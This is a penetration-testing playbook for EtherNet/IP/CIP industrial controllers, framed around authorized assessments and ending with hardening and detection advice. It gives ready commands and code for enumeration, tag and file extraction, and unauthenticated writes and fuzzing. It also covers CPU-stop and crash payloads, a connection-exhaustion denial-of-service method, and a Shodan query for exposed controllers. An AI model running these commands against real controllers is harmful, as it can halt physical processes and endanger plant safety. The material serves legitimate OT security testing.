# EtherNet/IP (CIP) Field Playbook

## Scope and Preconditions

**When to use:** Targeting OT controllers exposing EtherNet/IP — overwhelmingly Allen‑Bradley / Rockwell (ControlLogix, CompactLogix, MicroLogix, Micro800) — when TCP/UDP 44818 is reachable.

**Read this before any active step.** Base EtherNet/IP has no authentication. Anyone who reaches TCP/44818 can open a session, walk the CIP object model, read tags and attributes, and in many deployments write them. Active testing therefore *is* a control action on a physical process.

| Precondition | Detail |
|---|---|
| Authorization | Written scope naming the target IPs, the maintenance window, and which of: passive capture, read-only enumeration, write validation, destructive control. |
| Process safety | Confirm no hazardous state, and know the manual/emergency stop and the restart procedure before touching a live PLC. |
| Destructive steps | STOP CPU, crash CPU, crash Ethernet, reset Ethernet, and connection-exhaustion tests require explicit written approval and a scheduled window. All OIDA destructive flags additionally require `--confirm`. |
| Keyswitch | Physical keyswitch in RUN blocks program downloads and many write paths regardless of CIP access; REMOTE does not. Record the key position before testing — it explains both failures and successes. |
| CIP Security | Optional ODVA extension; TLS on explicit messaging, DTLS typically on UDP 2221, X.509 or PSK. **Off by default.** If classes 0x5D–0x5F exist, the target is not base EtherNet/IP and TLS may be enforced — verify before sending cleartext CIP. |
| Connectivity | Raw-socket broadcast discovery needs root and the discovery extra. Passive capture needs span/tap placement or a host capture point. |

**Transport map (do not confuse the two surfaces):**

```
PORT STATE SERVICE
44818/tcp open EtherNet-IP-2
44818/udp open EtherNet-IP-2
2222/udp open EtherNet-IP-1 # implicit I/O (producer/consumer)
```

- **TCP 44818 — explicit messaging.** Request/reply configuration and diagnostics: attribute read/write, tag upload, file transfer. This is the pentest surface.
- **UDP 44818 — discovery.** ListIdentity and other discovery commands answer here too.
- **UDP 2222 — implicit I/O.** Cyclic real-time I/O between scanner and adapters, typically multicast. Out of scope except for discovery side-effects.

## Encapsulation Header and Command Codes

**When to use:** Before crafting raw packets, or when a capture must be read field by field.

Every EtherNet/IP message (TCP and UDP) begins with a fixed 24-byte header: 2-byte command, 2-byte length, 4-byte session handle, status, 8-byte sender context, options.

| Code | Command | Transport | Use |
|---|---|---|---|
| 0x0004 | ListServices | TCP/UDP | Enumerate supported encapsulation services |
| 0x0063 | ListIdentity | TCP/UDP | Vendor, product name/code, serial, revision, state |
| 0x0064 | ListInterfaces | TCP/UDP | CIP transport interfaces |
| 0x0065 | RegisterSession | TCP | Open session; returns the session handle |
| 0x0066 | UnregisterSession | TCP | Tear down session |
| 0x006F | SendRRData | TCP | Unconnected (UCMM) explicit request/reply |
| 0x0070 | SendUnitData | TCP | Connected explicit messaging |

**Session handle is a correlation token, not a credential.** RegisterSession returns it and it must be echoed on subsequent explicit requests; possessing it grants nothing. ListIdentity needs no session at all, which is why every EtherNet/IP device must answer it and why it is the universal discovery primitive.

## CIP Object Model and Service Codes

**When to use:** Translating a raw probe into a meaningful claim ("this attribute is the IP config" / "this service resets the controller").

Explicit messaging = run one service code against one Class/Instance/Attribute path.

| Class | Object | Why it matters |
|---|---|---|
| 0x01 | Identity | Vendor/product/serial/revision; Reset service lives here |
| 0x02 | Message Router | Routes explicit messages to target objects |
| 0x04 | Assembly | I/O data blocks used by implicit connections |
| 0x06 | Connection Manager | Forward_Open/Forward_Close, CIP routing |
| 0x37 | File | File upload/download (firmware, configs, EDS) |
| 0xF5 | TCP/IP Interface | IP address, config method (Static/BOOTP/DHCP) |
| 0xF6 | Ethernet Link | Link counters/config |
| 0x5D–0x5F | CIP Security / EtherNet/IP Security / Certificate Mgmt | Security posture; present only when CIP Security is supported |
| 0x64–0xC7 | Vendor-specific | Logix tag tables, firmware primitives, controller control |

Service codes: `0x01` Get_Attributes_All, `0x0E` Get_Attribute_Single, `0x10` Set_Attribute_Single, `0x05` Reset, `0x54` Forward_Open, `0x4E` Forward_Close. Rockwell Logix adds vendor services `0x4C` Read Tag, `0x4D` Write Tag, `0x52` Read Tag Fragmented for the symbolic tag table.

**Reachability of vendor classes 0x40–0xC7 from a non-engineering source is itself a finding** — they expose firmware and controller-control primitives that Identity-only ACLs miss.

## Passive Reconnaissance

**When to use:** Always first, and always before sending a packet. Plaintext EtherNet/IP on 44818 means a capture hands you the device inventory, the CIP paths in use, and any write/control activity. Zero risk to the process.

1. Capture at a span port, tap, or on a host that already sees the traffic.
2. Filter for the protocol.
3. Group by session with OIDA to see who talks to what.

Wireshark/tshark display filters:

```
enip # all EtherNet/IP encapsulation
enip.command == 0x0063 # ListIdentity (device inventory)
enip.command == 0x0065 # RegisterSession (new explicit sessions)
cip # all CIP
cip.sc == 0x10 # Set_Attribute_Single (attribute writes)
cip.sc == 0x4d # Logix Write Tag (tag writes)
cip.sc == 0x54 # Forward_Open (connection setup)
cip.class >= 0x40 # access to vendor-specific classes
```

OIDA parses a capture offline and groups EtherNet/IP into per-session views: CIP servers/clients, encapsulation commands and CIP service codes each uses, class/instance/attribute paths touched, and ListIdentity device info — flagging writes and vendor-class access.

```
oida pcap capture.pcap --protocols enip # EtherNet/IP + CIP passive analysis
oida pcap capture.pcap --protocols ics # all ICS listeners (enip + others)
```

**Preconditions:** pcap stack installs with `pip install 'oida-ics[pcap]'`. The passive listener token is `enip` (its required tshark layers are `enip` and `cip`).

## Port Scanning and Version Fingerprinting

**When to use:** Establishing which hosts speak EtherNet/IP before any CIP traffic.

1. TCP sweep of 44818 with service detection.
2. UDP sweep of 44818 — ListIdentity also answers over UDP, and UDP may be filtered differently from TCP.
3. Optionally confirm implicit I/O on UDP 2222.

```
nmap -p 44818 --open -sV # fingerprint the EtherNet/IP service
nmap -p 44818 --script enip-info # CIP identity: vendor/product/serial/rev/type
nmap -sU -p 44818 --script enip-info # same over UDP (ListIdentity also answers on UDP)
```

**Preconditions:** `enip-info` NSE sends one bare Request Identity request and parses vendor, product name, product code, serial number, device type, revision, status and state — the same fields as a ListIdentity reply. One request is low-impact, but run it against live controllers only under authorization.

## Raw ListIdentity Probing

**When to use:** NSE is unavailable, or you need to compare TCP vs UDP discovery filtering on a device by hand.

**Preconditions:** `socat` installed; UDP send/receive permitted. The 24-byte encapsulation header is the entire request — command 0x0063, length, zero session handle, zero context, zero options.

1. Send the raw ListIdentity over UDP and dump the reply in hex.
2. Repeat over TCP if UDP appears filtered.

```
pip3 install cpppo
python3 -m cpppo.server.enip.list_services --udp --broadcast --list-identity -a
```

```
# Raw 24-byte ListIdentity over UDP, no dependencies
IP=192.0.2.10
printf '630000000000000000000000000000000000000000000000' | xxd -r -p | \
timeout 3 socat -T2 - UDP-DATAGRAM:$IP:44818 | xxd
```

## Active ICS Discovery Sweep

**When to use:** You need device inventory for a whole segment; unicast scanning subnet-by-subnet is too slow.

1. Run the active sweep rate-limited.
2. Narrow to the protocols in scope.
3. Record vendor, product, firmware, serial and IP of every responder.

```
oida discovery --active --ics-only # active ICS sweep incl. EtherNet/IP ListIdentity
oida discovery --active --subnet 192.168.1.0/24 --rate-limit 10 # OT-safe, rate-limited
oida discovery --active --no-bacnet --no-knx # narrow to the ICS protocols you want
```

**Preconditions:** broadcast discovery uses raw sockets, so it needs the discovery extra (`pip install 'oida-ics[discovery]'`) plus the EtherNet/IP stack, and typically root. Per-protocol `--no-` toggles exist; `--no-ethernetip` disables the EtherNet/IP probe.

**Field notes:** `--rate-limit 10` throttles active probing so a sweep does not flood a fragile OT segment. Broadcasting from a host on the OT VLAN is far less revealing than from the IT side — it also answers "is broadcast discovery filtered".

## OIDA EtherNet/IP Module Setup

**When to use:** Before any OIDA `ethernetip` command.

**Preconditions:** `pip install 'oida-ics[ethernetip]'` (pulls pycomm3). The module auto-selects pycomm3's LogixDriver for Rockwell Logix PLCs and falls back to the generic CIPDriver.

## OIDA: Enumeration and Object Discovery

**When to use:** Mapping the CIP object tree of a known device, read-only.

1. Connect and pull identity.
2. Enumerate standard CIP classes.
3. Drill vendor classes with a bounded attribute count.
4. Only then consider write validation.

```
oida ethernetip # connect, ListIdentity, map the CIP object tree
oida ethernetip --list-services # ListServices (encapsulation services)
oida ethernetip --list-interfaces # ListInterfaces
oida ethernetip -e # enumerate CIP objects (classes 0x01-0xFF)
oida ethernetip -a # enumerate-all: identity+services+interfaces+objects+security
oida ethernetip -d # deep-scan: parse Parameter/File/Port/vendor objects
oida ethernetip --full-enum --exploreclass 0x40-0xC7 --maxattributes 50 # probe vendor classes in detail
```

**Field notes:** `-e` / `--enumerate-objects` walks the standard CIP class range. `--full-enum` forces a brute probe of every class 0x01–0xFF instead of trusting the Message Router's object list. `--exploreclass` (e.g. `0x1`, `2`, `0x9f`) drills specific classes; `--maxattributes` caps attributes tested per class.

## OIDA: CIP Security Posture Check

**When to use:** Determining whether the target is base EtherNet/IP or has CIP Security deployed — this changes every later step (TLS, certificates, possible session failures).

```
oida ethernetip --check-security # on by default; reports classes 0x5D/0x5E/0x5F presence
oida ethernetip --dump-security # heavy per-host certificate download + Password Authenticator read (opt-in)
```

**Preconditions:** `--check-security` runs by default with the module. `--dump-security` is opt-in and downloads certificates per host — heavier on the wire and on the device; schedule it, do not add it to a scan loop.

**Interpret:** classes 0x5D / 0x5E / 0x5F absent → base EtherNet/IP, no transport security, plaintext sessions and I/O with no integrity. Present but factory-default (self-signed / default PSK / no password set) → security theatre. Present and enforced → CIP Security is doing real work; re-validate scope before further testing.

## OIDA: Logix Tag Table Extraction

**When to use:** Rockwell Logix only, when you need to prove unauthenticated read of process state or identify control-relevant tags.

1. Upload the tag database and UDT/AOI definitions.
2. Dump tag values to disk for offline analysis.

```
oida ethernetip --full-scan # upload tag database + UDT/AOI definitions (Logix only)
oida ethernetip --show-udts # print UDT/AOI structure definitions (Logix only)
oida ethernetip --dump-tags --tag-output ./tags # dump all tag values to files (Logix only)
```

**Field notes:** Logix tags are symbolic, not register addresses — there is no Modbus-style numeric map. External Access and controller/routine source protection, where configured, are what limit this, not the protocol. Treat tag *names* as the finding: `*ESTOP*`, `*VALVE*OPEN*`, `*INTERLOCK*`, `*SETPOINT*` flag for write validation in the next step.

## OIDA: Backplane and Chassis Routing

**When to use:** Chassis-mounted Logix systems where the CPU is not at the addressed IP, or when you need per-slot inventory.

1. Discover chassis topology: ports, slots, valid routes.
2. Read assembly I/O per slot.
3. Enumerate CIP objects per slot.

```
oida ethernetip --discover-routes # map chassis: ports, slots, valid routes
oida ethernetip --route-path '1/2,1/0' --slot 0 # route backplane -> slot2 -> slot0 CPU
oida ethernetip --discover-routes --enumerate-slot-objects # enumerate CIP objects per slot
oida ethernetip --discover-routes --read-slot-io # read assembly I/O per slot
```

## OIDA: File Object Download

**When to use:** Pulling firmware, configuration, EDS and logs to prove what the controller is and how it is configured.

```
oida ethernetip -D --file-output ./loot --max-file-size 1048576 # download File Object contents
```

**Preconditions:** Class 0x37 is frequently readable with no authentication. `--max-file-size` bounds each transfer — raise it only deliberately, since large objects can stall a controller's file service.

## OIDA: Write Access Validation

**When to use:** Confirming whether an unauthenticated remote host can change controller state. Requires write authorization in scope.

1. Enumerate first so there are known attribute targets.
2. Test writes.

```
oida ethernetip --write --full-enum --confirm # test write access (Set_Attribute_Single)
oida ethernetip --write --full-enum --fuzz --confirm # fuzz writable attributes found by --write
```

**Preconditions:** `--write` issues live Set_Attribute_Single writes and therefore requires `--confirm`. It has no targets until `--exploreclass` or `--full-enum` has identified attributes — always pair them. `--fuzz` mutates those writable attributes with edge-case values, requires `--confirm`, and only fuzzes attributes `--write` proved writable; bound it with `--fuzz-iterations`.

**Field notes:** Prefer a benign attribute for the first write. A Set_Attribute_Single to a setpoint, a motor enable, or an output force is a control action on a physical process, not a config tweak.

## OIDA: Destructive Control Commands

**When to use:** Only to demonstrate impact under explicit written authorization, in a maintenance window, with the process in a safe state and a known-good restart procedure. These are the DigitalBond Basecamp CIP payloads.

```
oida ethernetip --cpu-stop --confirm # CPU STOP (HALTS the PLC)
oida ethernetip --crash-cpu --confirm # malformed CIP to crash the CPU
oida ethernetip --crash-ethernet --confirm # crash the Ethernet card (disconnects device)
oida ethernetip --reset-ethernet --confirm # reset the Ethernet interface
```

**Preconditions:** all four refuse to run without `--confirm`; they are directly destructive — process trip or device disconnect. Verify the keyswitch position and source protection first: with the keyswitch in RUN or source protection enabled, a write-path payload may be rejected, which is itself the finding.

**Mapping:** CPU STOP via a Connection Manager Forward_Open; malformed CIP crash; a bad TCP/IP-Interface write for the Ethernet crash; an Identity Reset for the interface reset.

## Forward_Open Connection Exhaustion

**When to use:** Availability/resilience testing in an authorized resilience window only. Not routine enumeration.

1. Fix a baseline: watch accepted Forward_Open / Forward_Close balance, unique connection IDs, module resource counters.
2. Issue Forward_Open with changing originator serial values, all inside one TCP stream — each distinct originator allocates a distinct connection.
3. Escalate until a known-good client fails to connect; stop there and record the count.

**Reference data point:** on a tested ControlLogix 1756‑EN4T, roughly 32–128 outstanding connections were enough to deny legitimate connections. The threshold and recovery behaviour are implementation-dependent — do not carry the number over to another platform.

**Observability:** `enip.command == 0x0065` for session setup, `cip.sc == 0x54` for Forward_Open.

## Manual Enumeration with pycomm3

**When to use:** Odd class/instance/attribute paths, or control primitives no tool exposes cleanly.

**Preconditions:** `pycomm3` installed; the target reachable on TCP 44818; for Logix tag services, connected messaging must be permitted by the target.

1. Generic CIP: Get_Attribute_Single (0x0E) against Identity (class 0x01) instance 1 attribute 7 = product name. `connected=False` = UCMM / SendRRData.
2. Logix: upload the tag list, then read a tag by name.

```
from pycomm3 import CIPDriver, LogixDriver

# Generic CIP: Get_Attribute_Single (service 0x0E) on Identity (class 0x01),
# instance 1, attribute 7 = product name. connected=False = UCMM / SendRRData.
with CIPDriver('10.10.10.10') as drv:
    resp = drv.generic_message(
        service=0x0E,
        class_code=0x01,
        instance=1, attribute=7,
        connected=False,
    )
    print('Product name:', resp.value)

# Rockwell Logix: enumerate and read the symbolic tag table
with LogixDriver('10.10.10.10') as plc:
    print(plc.info) # identity, revision, tasks
    for tag in plc.get_tag_list(): # upload the tag database
        print(tag)
    print(plc.read('MyTag')) # read a tag value by name
```

**Messaging flavours:** unconnected (UCMM, SendRRData) needs no prior Forward_Open and is the quick path for identity/attribute reads. Connected messaging (Forward_Open then SendUnitData) is required for Logix tag services and higher throughput. The `connected=` flag on `generic_message` picks between them.

## Impact Paths and Attack Mapping

**When to use:** Writing the findings section and justifying severity.

| Path | Mechanism | Result |
|---|---|---|
| Unauthenticated read | Identity, TCP/IP config, assemblies, full Logix tag table and values, File Object contents | Complete disclosure of device, configuration, firmware and process state |
| Unauthenticated write | Set_Attribute_Single or Logix Write Tag from any reachable host | Controller state change; setpoint, motor enable or output force = control action on a physical process |
| Unauthenticated control / DoS | Basecamp chain: STOPCPU, CRASHCPU, CRASHETHER | Halts or disconnects unprotected controllers with single CIP messages; effective wherever CIP Security and keyswitch/source protection are absent |
| No transport security | No CIP Security → plaintext sessions and I/O, no integrity | Captured explicit sessions can be understood and replayed |

MITRE ATT&CK for ICS maps control writes as Unauthorized Message: Command Message (T1692.001).

## Assessment Workflow

1. Discover devices and pull identity — `enip-info`, `oida discovery --active`, `oida ethernetip`.
2. Enumerate the CIP object model read-only — `-e`, then `--full-enum --exploreclass 0x40-0xC7`.
3. On Logix, upload the tag table and read values — `--full-scan`, `--dump-tags`; pull File Object — `-D`.
4. Only then, under authorization, validate write access — `--write --full-enum --confirm`.
5. Only in scope and in a maintenance window, run the destructive commands.

## Hardening

- Keep EtherNet/IP on an isolated OT segment. Never route TCP/UDP 44818 (or UDP 2222) to IT or remote-access networks.
- Restrict TCP/UDP 44818 to documented engineering and SCADA hosts only.
- Enable CIP Security (TLS/DTLS with X.509) on controllers that support it.
- Set per-routine source protection and tag External Access = None on critical tags.
- Leave the controller keyswitch in RUN for physical write lockout.
- Alert on state-change CIP service codes (`cip.sc == 0x10`, `cip.sc == 0x4d`) and on bulk ListIdentity probes (`enip.command == 0x0063`).

## Shodan

```
port:44818 "product name"
```
